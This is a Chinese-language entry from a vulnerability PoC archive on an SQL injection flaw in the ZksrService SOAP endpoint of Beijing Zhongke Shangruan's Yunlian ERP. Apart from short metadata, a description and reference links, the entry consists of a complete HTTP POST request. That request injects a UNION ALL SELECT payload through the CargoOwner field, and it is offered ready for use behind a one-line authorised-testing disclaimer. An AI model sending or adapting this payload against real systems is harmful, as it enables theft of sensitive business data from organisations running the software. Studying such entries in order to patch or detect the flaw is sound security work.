---
title: 北京中科商软软件有限公司云连ERP ZksrService 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 云连ERP
published: '2024-12-17'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8608.html
biupoc_url: https://poc.biu.life/ti/ygkghf7l-Blo8AQv_-xqcSyDP8hpEexUA8EqYUmKxI1rixskexTeu5IfYJGQjnBwa0Q5qjiWNW8jJuk_3ddYcGCJ3NEjR_dXknNmtJhv3nYUy_Sb8yNzSkwdTxcnmem_2Z4exnp6OFidWA
references:
- https://ddpoc.com/DVB-2024-8608.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FZksrService%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3627337.html
- https://github.com/Nriver/wy876-POC
- http://download.csdn.net/blog/column/12845133/144531509
- https://www.ddpoc.com/DVB-2024-8609.html
- https://github.com/eeeeeeeeee-code/POC
---

# 北京中科商软软件有限公司云连ERP ZksrService 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ygkghf7l-Blo8AQv_-xqcSyDP8hpEexUA8EqYUmKxI1rixskexTeu5IfYJGQjnBwa0Q5qjiWNW8jJuk_3ddYcGCJ3NEjR_dXknNmtJhv3nYUy_Sb8yNzSkwdTxcnmem_2Z4exnp6OFidWA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：云连ERP
- **收录日期**：2024-12-17
- **PoC 状态**：Public

## 描述

北京中科商软软件有限公司成立于2005年12月05日，注册地位于北京市,该公司经营范围包括应用软件服务；计算机系统服务；技术开发、技术转让、技术服务；北京中科商软软件有限公司中科云连ERPZksrService 存在SQL注入漏洞，攻击者可获取数据库敏感信息，造成信息泄露。

## PoC

```http
POST /services/ZksrService HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Safari/537.36
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
SOAPAction: ""
Content-Type: text/xml; charset=UTF-8
Connection: close
 
<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.service.chaosZ.com">
<soapenv:Header/>
    <soapenv:Body>
        <web:getItemInfo soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
            <data xsi:type="soapenc:string" xmlns:soapenc="http://schemas.xmlsoap.org/soap/encoding/">{"CargoOwner":"1' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,CHAR(113)+CHAR(112)+CHAR(122)+CHAR(120)+CHAR(113)+CHAR(72)+CHAR(107)+CHAR(78)+CHAR(109)+CHAR(100)+CHAR(82)+CHAR(69)+CHAR(83)+CHAR(118)+CHAR(67)+CHAR(88)+CHAR(109)+CHAR(100)+CHAR(97)+CHAR(105)+CHAR(115)+CHAR(65)+CHAR(107)+CHAR(117)+CHAR(84)+CHAR(74)+CHAR(100)+CHAR(114)+CHAR(116)+CHAR(109)+CHAR(106)+CHAR(119)+CHAR(88)+CHAR(65)+CHAR(108)+CHAR(117)+CHAR(110)+CHAR(109)+CHAR(118)+CHAR(106)+CHAR(65)+CHAR(77)+CHAR(68)+CHAR(112)+CHAR(74)+CHAR(113)+CHAR(112)+CHAR(118)+CHAR(122)+CHAR(113),NULL-- qfYz"}
            </data>
        </web:getItemInfo>
    </soapenv:Body>
</soapenv:Envelope>
```

独立文件：[`pocs/2024/2024_北京中科商软软件有限公司云连erp-zksrservice-存在sql注入漏洞.http`](../../pocs/2024/2024_北京中科商软软件有限公司云连erp-zksrservice-存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8608.html
- https://ddpoc.com/DVB-2024-8608.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FZksrService%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3627337.html
- https://github.com/Nriver/wy876-POC
- http://download.csdn.net/blog/column/12845133/144531509
- https://www.ddpoc.com/DVB-2024-8609.html
- https://github.com/eeeeeeeeee-code/POC
